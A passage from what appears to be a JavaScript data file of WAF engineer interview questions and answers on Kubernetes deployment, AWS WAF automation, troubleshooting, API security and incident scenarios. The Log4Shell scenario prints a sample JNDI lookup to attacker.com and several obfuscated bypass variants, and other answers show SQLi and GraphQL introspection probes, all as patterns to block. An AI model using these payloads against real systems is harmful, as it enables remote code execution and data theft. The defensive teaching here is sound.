Installation (Helm):
helm repo add nginx-stable https://helm.nginx.com/stable
helm install nginx-ingress nginx-stable/nginx-ingress \
  --set controller.image.repository=private-registry/nginx-plus-ingress \
  --set controller.appprotect.enable=true \
  --set controller.appprotectdos.enable=true

WAF Policy as Kubernetes CRD:
# ap-policy.yaml
apiVersion: appprotect.f5.com/v1beta1
kind: APPolicy
metadata:
  name: prod-waf-policy
spec:
  policy:
    enforcementMode: blocking
    signature-sets:
      - name: "All Signatures"
        block: true
        alarm: true
    template:
      name: POLICY_TEMPLATE_NGINX_BASE

Log Profile CRD:
apiVersion: appprotect.f5.com/v1beta1
kind: APLogConf
metadata:
  name: waf-log
spec:
  content:
    format: default
    max_request_size: any
  filter:
    request_type: all

Ingress Annotation (apply policy):
apiVersion: networking.k8s.io/v1
kind: Ingress
metadata:
  name: prod-ingress
  annotations:
    appprotect.f5.com/app-protect-policy: "default/prod-waf-policy"
    appprotect.f5.com/app-protect-security-log: "default/waf-log"
    appprotect.f5.com/app-protect-security-log-destination: "stderr"

Per-path WAF policies are also supported via VirtualServer CRDs for fine-grained control.`,
                tags: ["L2", "K8s"],
            },
            {
                q: "What is the difference between runc, Docker, and LXC container runtimes? Why does a WAF engineer need to know this?",
                a: `Container Runtime Stack:

High-level (Docker, containerd, CRI-O):
• Provide user-friendly interface (docker run, docker build)
• Handle image pulling, networking, volumes
• Delegate to low-level runtime for actual container execution

Low-level (runc, crun):
• OCI-compliant runtime
• Actually creates Linux namespaces and cgroups
• Sets up the container filesystem (pivot_root)
• Docker uses runc by default

LXC (Linux Containers):
• System container technology (full OS in container)
• Older approach, predates Docker
• Uses Linux namespaces + cgroups directly
• More like lightweight VMs than app containers
• Still used in some legacy environments (Proxmox)

WAF Engineer Relevance:

1. NGINX App Protect in containers:
   Understanding runc helps debug container startup issues, resource limits (cgroup memory/CPU for WAF process)

2. Container escape vulnerabilities:
   runc had CVE-2019-5736 — container escape via /proc/self/exe
   WAF engineers need to understand if WAF containers are properly isolated

3. Privileged containers:
   Running WAF containers with --privileged breaks namespace isolation
   Never run WAF/security tooling in privileged mode

4. Seccomp/AppArmor profiles:
   Apply to WAF containers to restrict syscalls available to container process

5. Image scanning:
   WAF images should be scanned for CVEs (Trivy, Snyk) before deployment

6. Kubernetes admission control:
   Use OPA/Gatekeeper to enforce WAF sidecar injection on all pods`,
                tags: ["L2", "K8s"],
            },
            {
                q: "How would you deploy WAF as a sidecar pattern in Kubernetes?",
                a: `Sidecar WAF Pattern:
Instead of a centralized ingress WAF, each pod gets a WAF sidecar container that intercepts traffic before it reaches the application container.

Pod Spec:
apiVersion: v1
kind: Pod
metadata:
  name: app-with-waf
spec:
  containers:
  # WAF sidecar
  - name: nginx-waf
    image: nginx-plus-with-app-protect:latest
    ports:
    - containerPort: 80
    volumeMounts:
    - name: waf-config
      mountPath: /etc/nginx
    - name: waf-policy
      mountPath: /etc/app_protect

  # Application container
  - name: app
    image: my-app:latest
    ports:
    - containerPort: 8080   # not exposed externally
  
  volumes:
  - name: waf-config
    configMap:
      name: nginx-waf-config
  - name: waf-policy
    configMap:
      name: waf-policy-json

Traffic Flow:
External → Service (port 80) → WAF sidecar (port 80) → App container (localhost:8080)

NGINX sidecar proxies to localhost:
location / {
  proxy_pass http://localhost:8080;
  app_protect_enable on;
  app_protect_policy_file /etc/app_protect/policy.json;
}

Pros:
• Per-service WAF policies
• Policy as code in Git
• Zero-trust model (every service protected)
• Independent scaling with the app

Cons:
• Resource overhead per pod (CPU/memory for WAF process)
• Complex policy management at scale (use Helm/GitOps)
• Requires WAF image in every pod (image size, pull time)

Alternative: Istio service mesh with Envoy as sidecar + WASM filter for WAF rules`,
                tags: ["L3", "K8s"],
            },
        ],
    },
    {
        id: "scripting",
        label: "Scripting & Automation",
        icon: "💻",
        color: "#a78bfa",
        questions: [
            {
                q: "Write a Python script to parse AWS WAF logs and extract top blocked IPs.",
                a: `AWS WAF logs are stored in S3 as JSON (one record per line, GZIP'd). Here's a production-grade parser:

import boto3
import gzip
import json
from collections import Counter
from datetime import datetime, timedelta

def fetch_waf_logs(bucket, prefix, hours=24):
    """Fetch WAF logs from S3 for last N hours."""
    s3 = boto3.client('s3')
    blocked = []
    
    # List objects in S3 prefix
    paginator = s3.get_paginator('list_objects_v2')
    cutoff = datetime.utcnow() - timedelta(hours=hours)
    
    for page in paginator.paginate(Bucket=bucket, Prefix=prefix):
        for obj in page.get('Contents', []):
            if obj['LastModified'].replace(tzinfo=None) < cutoff:
                continue
            
            # Download and decompress log file
            response = s3.get_object(Bucket=bucket, Key=obj['Key'])
            content = response['Body'].read()
            
            if obj['Key'].endswith('.gz'):
                content = gzip.decompress(content)
            
            # Parse each line as JSON
            for line in content.decode('utf-8').splitlines():
                if not line.strip():
                    continue
                try:
                    record = json.loads(line)
                    if record.get('action') == 'BLOCK':
                        blocked.append({
                            'ip':      record['httpRequest']['clientIp'],
                            'uri':     record['httpRequest']['uri'],
                            'country': record['httpRequest'].get('country', 'unknown'),
                            'rule':    record.get('terminatingRuleId', 'unknown'),
                            'time':    record['timestamp']
                        })
                except json.JSONDecodeError:
                    continue
    return blocked

def analyze_blocks(blocked):
    """Analyze blocked requests and print top offenders."""
    if not blocked:
        print("No blocked requests found.")
        return
    
    ip_counts    = Counter(r['ip'] for r in blocked)
    rule_counts  = Counter(r['rule'] for r in blocked)
    country_cnts = Counter(r['country'] for r in blocked)
    
    print(f"\\n=== WAF Block Analysis (last 24h) ===")
    print(f"Total blocked requests: {len(blocked)}")
    
    print("\\nTop 10 Blocked IPs:")
    for ip, count in ip_counts.most_common(10):
        print(f"  {ip:<20} {count:>6} requests")
    
    print("\\nTop Rules Triggered:")
    for rule, count in rule_counts.most_common(5):
        print(f"  {rule:<45} {count:>6}")
    
    print("\\nTop Countries:")
    for country, count in country_cnts.most_common(5):
        print(f"  {country:<10} {count:>6}")

if __name__ == "__main__":
    BUCKET = "my-waf-logs-bucket"
    PREFIX = "AWSLogs/123456789/WAFLogs/us-east-1/prod-web-acl/"
    
    print("Fetching WAF logs from S3...")
    blocked = fetch_waf_logs(BUCKET, PREFIX, hours=24)
    analyze_blocks(blocked)`,
                tags: ["L2", "Python"],
            },
            {
                q: "Write a Terraform module to deploy AWS WAF with standard OWASP rules.",
                a: `# modules/waf/main.tf

variable "name"          { type = string }
variable "scope"         { default = "REGIONAL" }  # or CLOUDFRONT
variable "alb_arn"       { type = string }
variable "rate_limit"    { default = 2000 }
variable "blocked_ips"   { type = list(string); default = [] }
variable "geo_block"     { type = list(string); default = [] }

# IP Set for manual blocklist
resource "aws_wafv2_ip_set" "blocked" {
  count              = length(var.blocked_ips) > 0 ? 1 : 0
  name               = "<var.name>-blocked-ips"
  scope              = var.scope
  ip_address_version = "IPV4"
  addresses          = var.blocked_ips
}

# Web ACL
resource "aws_wafv2_web_acl" "main" {
  name  = "<var.name>-web-acl"
  scope = var.scope
  default_action { allow {} }

  # Rule 1: Block manual IP blocklist
  dynamic "rule" {
    for_each = length(var.blocked_ips) > 0 ? [1] : []
    content {
      name     = "BlockListedIPs"
      priority = 0
      action   { block {} }
      statement {
        ip_set_reference_statement {
          arn = aws_wafv2_ip_set.blocked[0].arn
        }
      }
      visibility_config {
        cloudwatch_metrics_enabled = true
        metric_name                = "BlockListedIPs"
        sampled_requests_enabled   = true
      }
    }
  }

  # Rule 2: Rate Limiting
  rule {
    name     = "RateLimit"
    priority = 1
    action   { block {} }
    statement {
      rate_based_statement {
        limit              = var.rate_limit
        aggregate_key_type = "IP"
      }
    }
    visibility_config {
      cloudwatch_metrics_enabled = true
      metric_name                = "RateLimit"
      sampled_requests_enabled   = true
    }
  }

  # Rule 3: AWS Common Rule Set (OWASP Top 10)
  rule {
    name     = "CommonRuleSet"
    priority = 2
    override_action { none {} }
    statement {
      managed_rule_group_statement {
        name        = "AWSManagedRulesCommonRuleSet"
        vendor_name = "AWS"
      }
    }
    visibility_config {
      cloudwatch_metrics_enabled = true
      metric_name                = "CommonRuleSet"
      sampled_requests_enabled   = true
    }
  }

  # Rule 4: SQLi Rule Set
  rule {
    name     = "SQLiRuleSet"
    priority = 3
    override_action { none {} }
    statement {
      managed_rule_group_statement {
        name        = "AWSManagedRulesSQLiRuleSet"
        vendor_name = "AWS"
      }
    }
    visibility_config {
      cloudwatch_metrics_enabled = true
      metric_name                = "SQLiRuleSet"
      sampled_requests_enabled   = true
    }
  }

  # Rule 5: Geo Block
  dynamic "rule" {
    for_each = length(var.geo_block) > 0 ? [1] : []
    content {
      name     = "GeoBlock"
      priority = 4
      action   { block {} }
      statement {
        geo_match_statement {
          country_codes = var.geo_block
        }
      }
      visibility_config {
        cloudwatch_metrics_enabled = true
        metric_name                = "GeoBlock"
        sampled_requests_enabled   = true
      }
    }
  }

  visibility_config {
    cloudwatch_metrics_enabled = true
    metric_name                = "<var.name>-web-acl"
    sampled_requests_enabled   = true
  }
}

# Associate with ALB
resource "aws_wafv2_web_acl_association" "alb" {
  resource_arn = var.alb_arn
  web_acl_arn  = aws_wafv2_web_acl.main.arn
}

output "web_acl_arn" { value = aws_wafv2_web_acl.main.arn }
output "web_acl_id"  { value = aws_wafv2_web_acl.main.id }`,
                tags: ["L2", "Terraform"],
            },
            {
                q: "How would you automate WAF rule updates using Python and CI/CD?",
                a: `Architecture: Git → PR → CI/CD → WAF Rule Update

1. Store WAF config in Git (rules.json):
{
  "blocked_ips": ["1.2.3.4/32", "5.6.7.8/32"],
  "rate_limit": 2000,
  "geo_block": ["CN", "RU"],
  "custom_rules": [
    {
      "name": "BlockScanners",
      "priority": 5,
      "action": "BLOCK",
      "type": "user_agent",
      "values": ["sqlmap", "nikto", "nmap"]
    }
  ]
}

2. Python WAF updater script (update_waf.py):
import boto3, json, sys

def update_ip_set(waf, ip_set_id, ip_set_name, scope, new_ips):
    # Get current lock token (required for updates)
    resp = waf.get_ip_set(Name=ip_set_name, Scope=scope, Id=ip_set_id)
    lock_token = resp['LockToken']
    
    waf.update_ip_set(
        Name=ip_set_name, Scope=scope, Id=ip_set_id,
        Addresses=new_ips,
        LockToken=lock_token
    )
    print(f"Updated IP set with {len(new_ips)} IPs")

def apply_waf_config(config_file, env):
    waf = boto3.client('wafv2', region_name='us-east-1')
    
    with open(config_file) as f:
        config = json.load(f)
    
    # Update IP blocklist
    update_ip_set(
        waf,
        ip_set_id=config['ip_set_id'],
        ip_set_name=f"{env}-blocked-ips",
        scope="REGIONAL",
        new_ips=config['blocked_ips']
    )
    print(f"WAF config applied for env: {env}")

if __name__ == "__main__":
    apply_waf_config("rules.json", sys.argv[1])

3. GitHub Actions workflow (.github/workflows/waf-update.yml):
name: Update WAF Rules

on:
  push:
    branches: [main]
    paths: ['waf/rules.json']

jobs:
  update-waf:
    runs-on: ubuntu-latest
    steps:
    - uses: actions/checkout@v3
    
    - name: Configure AWS credentials
      uses: aws-actions/configure-aws-credentials@v2
      with:
        role-to-assume: arn:aws:iam::123456789:role/waf-updater-role
        aws-region: us-east-1
    
    - name: Validate rules.json
      run: python waf/validate_rules.py waf/rules.json
    
    - name: Apply WAF changes (staging)
      run: python waf/update_waf.py staging
    
    - name: Run WAF smoke test
      run: python waf/smoke_test.py https://staging.example.com
    
    - name: Apply WAF changes (production)
      if: success()
      run: python waf/update_waf.py production`,
                tags: ["L3", "Python"],
            },
        ],
    },
    {
        id: "troubleshooting",
        label: "Troubleshooting & RCA",
        icon: "🔧",
        color: "#f87171",
        questions: [
            {
                q: "Walk me through your WAF troubleshooting process when legitimate traffic is being blocked.",
                a: `Root Cause Analysis Process for WAF False Positives:

Step 1: Confirm the Issue
• Is traffic actually blocked (403) or is it a different error?
• Is it affecting all users or specific IPs/regions/endpoints?
• When did it start? (Was there a WAF rule change? App deployment?)

Step 2: Collect Data
• WAF logs: find the blocked request with requestId
• Application logs: correlate request ID or IP + timestamp
• Browser dev tools: capture exact headers, body of blocked request

AWS WAF - Get sample request:
aws wafv2 get-sampled-requests \
  --web-acl-arn <arn> \
  --rule-metric-name <triggering-rule> \
  --scope REGIONAL \
  --time-window StartTime=<epoch>,EndTime=<epoch> \
  --max-items 100

Step 3: Identify Triggering Rule
• Log field: terminatingRuleId (AWS) / ruleId_s (Azure) / matchedFieldName (F5)
• This tells you EXACTLY which rule blocked the request

Step 4: Analyze the Request
• What field triggered it? (URI, header, body parameter, cookie)
• Is the blocked content actually benign?
• Does the field contain characters that match an attack pattern?

Step 5: Resolution Options (choose narrowest fix):
Option A — Exclusion (preferred):
  Exclude the specific parameter/header from the specific rule
  AWS: add scope_down_statement to exempt the parameter
  Azure: add managed_rules exclusion for RequestArgNames
  
Option B — Custom allow rule (priority 0):
  Add an ALLOW rule with high priority for the specific URI + IP/header combo
  
Option C — Reduce rule sensitivity:
  Change rule from BLOCK to COUNT for specific managed rule

Option D — Override action (AWS):
  Change managed rule group override from none{} to count{}

Step 6: Validate Fix
• Test in staging
• Deploy to prod
• Confirm FP is resolved and attacks still blocked
• Document change with reason

Step 7: Document RCA
• What triggered it, why, what changed, fix applied, prevention`,
                tags: ["L2", "Operations"],
            },
            {
                q: "How do you approach Root Cause Analysis when WAF is causing intermittent 502/504 errors?",
                a: `502 Bad Gateway / 504 Gateway Timeout from WAF layer — systematic RCA approach:

Initial Triage Questions:
• Is WAF returning the error or the backend?
• Is it rate-limited to specific endpoints or global?
• Did it correlate with traffic spike, deployment, or WAF rule change?
• Is WAF CPU/memory at capacity?

Data Collection:

1. WAF metrics:
   AWS: CloudWatch → AWS/WAFV2 → AllowedRequests + BlockedRequests
   Check for sudden spikes in rule evaluation time

2. Load Balancer access logs:
   ALB logs show: WAF processing time, backend response time, error codes
   aws s3 cp s3://alb-logs/... . && grep " 502 " alb-access.log | head -50

3. WAF capacity check (AWS):
   WAF has a default capacity unit (WCU) limit of 1500
   aws wafv2 get-web-acl --name prod --scope REGIONAL
   Check: capacity field vs limit
   Too many complex rules = high WCU = rule evaluation slowdown

4. Backend health:
   Is it WAF timing out waiting for backend or WAF itself failing?
   Check ELB TargetResponseTime vs WAF processing time

Common Root Causes:
• WAF rule complexity too high → evaluation timeout
• WAF WCU capacity exceeded → degraded performance
• Request body too large → body inspection timeout
• SSL/TLS misconfiguration between WAF and backend
• Backend connection pool exhausted (WAF overwhelms backend)
• Log destination (Kinesis Firehose) throttling → WAF can't log → errors

Resolution Steps:
• Reduce WCU: simplify rules, consolidate IP sets
• Increase backend capacity (auto-scaling, connection limits)
• Tune request body size limit (Azure: max_request_body_size_in_kb)
• Switch non-critical rules to COUNT mode to reduce processing
• Scale Kinesis Firehose shards if log pipeline is bottleneck

Documentation:
Timeline → Data → Hypothesis → Test → Resolution → Prevention`,
                tags: ["L3", "Operations"],
            },
            {
                q: "How do you monitor WAF health and create meaningful dashboards?",
                a: `WAF Health Monitoring — Key Metrics and Dashboards:

Core WAF Metrics to Monitor:

1. Request Volume:
   • Total requests per minute
   • Allowed vs Blocked ratio
   • Normal: blocked should be <5% for most apps (depends on attack activity)

2. Block Rate by Rule:
   • Which rules are blocking most — helps identify attack trends
   • Sudden spike in specific rule = likely active attack

3. False Positive Indicator:
   • Monitor 403 error rate from application perspective
   • Sudden increase in 403s from known good IPs = WAF FP issue

4. Latency:
   • WAF processing time added (target: <5ms p99)
   • If WAF latency spikes → rule evaluation issue

AWS CloudWatch WAF Dashboard (Terraform):
resource "aws_cloudwatch_dashboard" "waf" {
  dashboard_name = "WAF-Monitoring"
  dashboard_body = jsonencode({
    widgets = [
      { type = "metric", properties = {
          title  = "WAF Allowed vs Blocked"
          metrics = [
            ["AWS/WAFV2", "AllowedRequests", "WebACL", "prod-acl"],
            ["AWS/WAFV2", "BlockedRequests",  "WebACL", "prod-acl"]
          ]
          period = 60, stat = "Sum"
      }},
      { type = "metric", properties = {
          title  = "Block Rate by Rule"
          metrics = [
            ["AWS/WAFV2", "BlockedRequests", "Rule", "SQLiRuleSet"],
            ["AWS/WAFV2", "BlockedRequests", "Rule", "CommonRuleSet"],
            ["AWS/WAFV2", "BlockedRequests", "Rule", "RateLimit"]
          ]
          period = 300, stat = "Sum"
      }}
    ]
  })
}

CloudWatch Alarms (alert on anomalies):
# Alert: sudden block spike (possible attack)
aws cloudwatch put-metric-alarm \
  --alarm-name WAF-BlockSpike \
  --namespace AWS/WAFV2 \
  --metric-name BlockedRequests \
  --threshold 1000 --period 60 \
  --comparison-operator GreaterThanThreshold \
  --alarm-actions <sns-arn>

Weekly Report Content:
• Total requests processed
• Block rate % (week over week)
• Top 10 blocked IPs + countries
• Top 5 triggered rules
• False positives resolved
• New rules added
• Open tuning items`,
                tags: ["L2", "Operations"],
            },
        ],
    },
    {
        id: "api-security",
        label: "API Security",
        icon: "🔗",
        color: "#86efac",
        questions: [
            {
                q: "What is API Security and how does WAF protect APIs?",
                a: `API Security involves protecting API endpoints from unauthorized access, abuse, and attacks. APIs are increasingly targeted because they directly expose business logic and data.

Common API Attacks:
1. Broken Object Level Authorization (BOLA/IDOR): /api/orders/1234 → /api/orders/5678
2. Excessive Data Exposure: API returns full object, client filters — attacker gets all fields
3. Mass Assignment: POST body with extra fields that modify privileged properties
4. Rate limiting abuse: scraping, brute force, credential stuffing
5. Injection via API parameters: SQLi/XSS in JSON body
6. JWT token attacks: none algorithm, weak secret brute force
7. GraphQL introspection abuse: attacker discovers full schema

WAF Protection for APIs:

1. Method enforcement (only allow expected HTTP verbs):
   Allow GET, POST on /api/v1/*
   Block PUT, DELETE on /api/v1/public/*

2. Rate limiting per API key:
   AWS WAF custom key by x-api-key header
   rate_based_statement { aggregate_key_type = "CUSTOM_KEYS" ... }

3. Request body schema validation:
   Azure WAF: request_body_check = true
   F5 ASM: parameter value constraints (type, length, regex)

4. Block API discovery attempts:
   Block requests containing introspection keywords for GraphQL
   (__schema, __type, __typename)

5. JWT validation (beyond WAF):
   WAF can check JWT presence but not signature validity
   Use API Gateway (AWS API Gateway, Kong, Apigee) for JWT validation

6. Content-Type enforcement:
   Block requests where Content-Type doesn't match body (JSON attack)

OWASP API Security Top 10 (2023):
API1: BOLA, API2: Broken Auth, API3: Broken Object Property Level Auth,
API4: Unrestricted Resource Consumption, API5: BFLA,
API6: Unrestricted Access to Sensitive Business Flows,
API7: SSRF, API8: Security Misconfiguration,
API9: Improper Inventory Management, API10: Unsafe Consumption of APIs`,
                tags: ["L2", "API"],
            },
            {
                q: "How would you protect a GraphQL API with WAF?",
                a: `GraphQL presents unique WAF challenges compared to REST APIs.

GraphQL Attack Vectors:

1. Introspection Queries (reconnaissance):
   { __schema { types { name fields { name } } } }
   → Reveals entire API schema to attacker

2. Denial of Service via Query Complexity:
   query {
     users { posts { comments { author { posts { comments { ... } } } } } }
   }
   → Deeply nested query exhausts server resources

3. Batch Query Abuse:
   Send 100 mutation operations in one request
   → Bypasses rate limiting

4. Injection via Variables:
   query { user(id: "1 OR 1=1") { email } }
   → SQLi through GraphQL variables

5. Field Duplication:
   Duplicate alias fields to force massive response

WAF Rules for GraphQL:

Rule 1: Block introspection in production:
# AWS WAF byte match on request body
statement {
  byte_match_statement {
    search_string = "__schema"
    field_to_match { body {} }
    positional_constraint = "CONTAINS"
    text_transformation { priority=0; type="NONE" }
  }
}

Rule 2: Limit request body size (prevent complex query DoS):
# Azure WAF
policy_settings { max_request_body_size_in_kb = 128 }

Rule 3: Rate limit GraphQL endpoint specifically:
statement {
  rate_based_statement {
    limit = 100  # stricter than general limit
    aggregate_key_type = "IP"
    scope_down_statement {
      byte_match { search_string="/graphql" field=uri_path }
    }
  }
}

Rule 4: Block known GraphQL attack patterns:
• aliased fields with same field >10 times
• query depth > 10 levels (application-level control needed)

Application-Level Controls (WAF cannot fully handle):
• Query depth limiting (graphql-depth-limit library)
• Query complexity scoring (graphql-cost-analysis)
• Disable introspection in production
• Persisted queries (whitelist only pre-approved queries)`,
                tags: ["L3", "API"],
            },
        ],
    },
    {
        id: "scenarios",
        label: "Scenario-Based",
        icon: "🎯",
        color: "#e879f9",
        questions: [
            {
                q: "SCENARIO: Your e-commerce platform is under a flash sale. Traffic spikes 10x and your WAF starts blocking 30% of legitimate checkout requests. Customers are screaming. What do you do — right now and long term?",
                a: `This is a false-positive crisis under load. You need to triage fast, restore revenue, then fix root cause.

IMMEDIATE (first 15 minutes):
1. Confirm it's WAF causing the blocks — not the app or CDN
   • Check ALB 403 rate vs WAF BlockedRequests metric — if they match, WAF is the culprit
   • Pull sample blocked requests: aws wafv2 get-sampled-requests ...
   • Identify the triggering rule (terminatingRuleId in logs)

2. Switch the offending rule to COUNT mode immediately
   • Do NOT disable the entire WAF — that's a security risk
   • Override just the high-FP rule: change override_action { none {} } → override_action { count {} }
   • Deploy via Terraform or AWS console — takes ~30 seconds to propagate

3. Verify checkout flow is restored — monitor 403 rate drop

SHORT TERM (next 2 hours):
4. Analyze what the rule was matching
   • Flash sales often have: high-frequency identical requests (bot-like pattern), promo codes that look like SQLi, unusual cart payloads, coupon strings with special chars like '--' or '%'
   
5. Add a scope-down exclusion — don't suppress the whole rule, just the specific parameter
   • e.g. exclude the 'promo_code' field from SQLi rule matching
   
6. Re-enable rule in BLOCK mode with the targeted exclusion applied

LONG TERM (post-incident):
7. Pre-test WAF rules before every major sale event
   • Create a load test script (k6) that mimics flash sale traffic patterns
   • Run it against staging with WAF in Prevention mode
   
8. Implement WAF rule staging pipeline
   • Staging WAF = strict rules
   • Prod WAF = tuned rules, updated only after staging validation

9. Set up CloudWatch alarm for FP rate (legitimate IPs hitting 403 >1%)

10. Document in runbook: "Flash sale WAF checklist" with pre-event validation steps

Key answer quality signal: You knew NOT to disable the whole WAF, you used COUNT mode as a surgical scalpel, and you already think about pre-event testing.`,
                tags: ["L2", "Incident"],
            },
            {
                q: "SCENARIO: Security team reports a zero-day exploit is actively targeting Apache Log4Shell (Log4j). It's Friday 6pm. Your company runs 40+ Java apps behind WAF. What's your response plan?",
                a: `Log4Shell (CVE-2021-44228) — attacker sends \${jndi:ldap://attacker.com/x} in any logged field (User-Agent, headers, URL). Log4j evaluates it and makes an outbound LDAP call, enabling RCE.

IMMEDIATE (first 30 minutes — virtual fire):
1. Assess exposure
   • Identify all Java apps behind WAF (check CMDB, application inventory)
   • Check if Log4j is in their dependency tree (ask app teams, check build artifacts)
   • Identify apps that log HTTP headers — highest risk

2. Deploy emergency WAF rule NOW (virtual patch):
AWS WAF — add to all Web ACLs:
   rule {
     name = "Log4ShellBlock"
     priority = 0   # highest priority
     action { block {} }
     statement {
       or_statement {
         # Block in User-Agent header
         byte_match_statement {
           search_string = "\${jndi:"
           field_to_match { single_header { name = "user-agent" } }
           positional_constraint = "CONTAINS"
           text_transformation { priority=0; type="URL_DECODE" }
         }
         # Block in all headers
         byte_match_statement {
           search_string = "jndi"
           field_to_match { all_headers {} }
           positional_constraint = "CONTAINS"
           text_transformation { priority=0; type="LOWERCASE" }
         }
         # Block in URI
         byte_match_statement {
           search_string = "\${jndi:"
           field_to_match { uri_path {} }
           positional_constraint = "CONTAINS"
         }
       }
     }
   }

3. Also block bypass variants (attackers move fast):
   \${j\${::-n}di:}  /  \${j\${lower:n}di:}  /  \${jndi:rmi://}  /  \${jndi:dns://}
   Add: text_transformation LOWERCASE + URL_DECODE + HTML_ENTITY_DECODE stacked

4. Check if AWS already pushed a managed rule update
   AWSManagedRulesKnownBadInputsRuleSet often gets updated for critical CVEs
   → Subscribe to AWS Security Bulletins

NEXT 2 HOURS:
5. Alert app teams — they need to patch Log4j (upgrade to 2.17.1+)
6. Enable egress firewall rules blocking outbound LDAP (389, 636) from app servers
7. WAF is a virtual patch — NOT a permanent fix. Track patching in JIRA

COMMUNICATION:
8. Send incident update to management every 30 minutes until contained
9. Document: discovery time, rule deployed time, apps confirmed patched

POST-INCIDENT:
10. Add Log4j-style detection to your permanent WAF ruleset (jndi: pattern)
11. Build internal runbook: "Emergency virtual patch deployment < 30 min"
12. Automate: Terraform pipeline to push emergency rules across all WAF instances in parallel`,
                tags: ["L3", "Incident"],
            },
            {
                q: "SCENARIO: You're onboarding a new microservices-based fintech application to WAF. The app has 15 services, uses gRPC internally, REST externally, and has strict PCI-DSS compliance requirements. Walk me through your onboarding approach.",
                a: `This is a complex onboarding — multiple protocols, compliance mandates, microservices architecture.

PHASE 1: Discovery & Architecture Review (Week 1)
1. Application mapping session with dev team:
   • Map all external-facing endpoints (REST APIs, webhooks, admin portals)
   • Identify data classification: which endpoints handle cardholder data (CHD)?
   • Understand auth mechanisms: OAuth2, JWT, API keys, mTLS?
   • Identify expected traffic patterns: rate, geo, user agents, payload sizes

2. Network topology:
   • gRPC internal = service mesh (Istio/Envoy) — WAF doesn't go here
   • REST external = public API Gateway or LB — WAF goes HERE
   • Draw traffic flow: Internet → WAF → API GW → REST services → gRPC mesh

3. PCI-DSS WAF requirements (Requirement 6.4):
   • WAF MUST be in Prevention mode for cardholder data environment (CDE)
   • Must log all traffic to/from CDE
   • Must be reviewed/updated for new vulnerabilities
   • Annual penetration test required

PHASE 2: WAF Design (Week 1-2)
4. Separate WAF policies by sensitivity:
   • Policy A (strict): endpoints touching CHD — /api/payments/*, /api/cards/*
   • Policy B (standard): non-PCI endpoints — /api/products/*, /api/users/*
   • Policy C (permissive): internal health checks, monitoring endpoints

5. Rule set selection for fintech:
   • OWASP Core Rules (SQLi, XSS, SSRF) — mandatory
   • API Security rules — critical for REST
   • Bot Control — protect against credential stuffing on /auth endpoints
   • Rate limiting: strict on /api/payments (50 req/min per user), loose on /api/catalog

PHASE 3: Deploy in Detection Mode (Week 2-3)
6. Deploy WAF in COUNT/Detection mode
7. Mirror real traffic (even 10% is fine initially)
8. Collect 2 weeks of logs — analyze:
   • What's being flagged? Legitimate or attack?
   • Any custom headers or auth tokens triggering SQLi rules?
   • Payment payloads triggering false positives?

9. Tune exclusions:
   • JWT tokens in Authorization header — may trigger injection rules
   • Card-related numeric strings — may trigger SQLi
   • Exclude specific parameters from specific rules (not globally)

PHASE 4: Prevention Mode & Validation (Week 3-4)
10. Enable Prevention on PCI endpoints first (mandatory for compliance)
11. Run OWASP ZAP + Burp Suite scan — validate WAF blocks OWASP Top 10
12. Run load test — ensure WAF adds <5ms latency (fintech SLA critical)
13. Penetration test sign-off for PCI assessor

PHASE 5: Documentation (ongoing)
14. WAF architecture diagram (HLD + LLD) for PCI assessor
15. Policy decision log: every rule and why it was added/excluded
16. Monitoring dashboard + alert runbook
17. Quarterly review schedule (PCI requirement)`,
                tags: ["L3", "Architecture"],
            },
            {
                q: "SCENARIO: WAF logs show a sudden 400% spike in blocked requests targeting /api/v1/login from 500 different IPs across 30 countries. What is happening and how do you respond?",
                a: `This is a textbook distributed credential stuffing attack. 500 IPs across 30 countries = botnet or residential proxy network trying to brute-force user accounts.

DIAGNOSIS (first 10 minutes):
1. Confirm attack pattern from WAF logs:
   • All targeting same endpoint: /api/v1/login
   • High volume, distributed source IPs (evades simple IP blocking)
   • POST requests with valid-looking payloads (username/password combos)
   • User-Agent strings: may be randomized or look like real browsers
   • Low per-IP rate (to evade rate limiting) but high aggregate rate

2. Check if existing WAF rate limiting is firing:
   • Per-IP rate limit: each IP sends only 5-10 req/min — below threshold
   • That's why it's getting through — distributed attack defeats per-IP rate limiting

IMMEDIATE RESPONSE:
3. Add aggregate rate limit on /api/v1/login endpoint:
   AWS WAF — rate limit by CONSTANT (global, not per-IP):
   rate_based_statement {
     limit = 500  # total login attempts per 5 min globally
     aggregate_key_type = "CONSTANT"
     scope_down_statement {
       byte_match { search_string="/api/v1/login"; field=uri_path }
     }
   }

4. Add CAPTCHA challenge for login endpoint:
   AWS WAF action: CAPTCHA (not BLOCK — reduces friction for legit users)
   action { captcha {} }

5. Geo-based throttling — if business doesn't operate in all 30 countries:
   Block or CAPTCHA traffic from unexpected geographies

6. Enable Bot Control managed rule (AWS) or equivalent:
   → Detects headless browsers, known bot signatures, token replay

MEDIUM TERM:
7. Coordinate with app team:
   • Enable account lockout after N failed attempts (app-level)
   • Implement MFA for high-value accounts
   • Monitor for successful logins from new IPs post-attack (account takeover)

8. Block known bad IP reputation lists:
   • AWS: AWSManagedRulesAmazonIpReputationList
   • Threat intel feed integration (AbusIPDB, Cloudflare lists)

9. Add JA3 fingerprinting if available:
   • F5 / Cloudflare support JA3 TLS fingerprints — bots reuse fingerprints
   • Block known malicious JA3 hashes

DETECTION & MONITORING:
10. Create CloudWatch alarm: >1000 blocked requests to /api/v1/login in 5 min → page on-call
11. Log all BLOCKED login attempts to SIEM with source IP, timestamp, user agent
12. Weekly report: credential stuffing trend analysis

This question tests: you know the difference between brute force (single IP) vs credential stuffing (distributed), and you know per-IP rate limiting alone doesn't stop it.`,
                tags: ["L2", "Incident"],
            },
            {
                q: "SCENARIO: You inherit a legacy WAF setup from a team that left. The WAF has 200+ custom rules, no documentation, and the business says 'don't break anything.' How do you audit and modernize it safely?",
                a: `This is a real-world situation. Undocumented WAF = technical debt + compliance risk. Approach methodically with zero-disruption.

PHASE 1: Understand What You Have (Week 1-2)
1. Export everything first — before touching anything:
   # AWS
   aws wafv2 list-web-acls --scope REGIONAL
   aws wafv2 get-web-acl --name <n> --scope REGIONAL --id <id> > current-config.json
   
   # F5 ASM
   tmsh save asm policy /Common/all-policies xml-file /var/tmp/backup-$(date +%Y%m%d).xml
   
   # Azure
   az network application-gateway waf-policy show --name <n> > policy-backup.json

2. Build a rule inventory spreadsheet:
   For each rule document:
   | Rule ID | Rule Name | Action | Priority | Created Date (from git/audit log) | Last Triggered | Notes |
   
3. Identify rule age and activity from logs:
   • Rules that haven't triggered in 6 months = candidates for review
   • Rules triggering >1000 times/day = critical, don't touch yet
   • Rules with zero triggers ever = possibly dead rules (safe to review)

4. Map rules to business context:
   • Talk to longest-tenured engineer/PM you can find
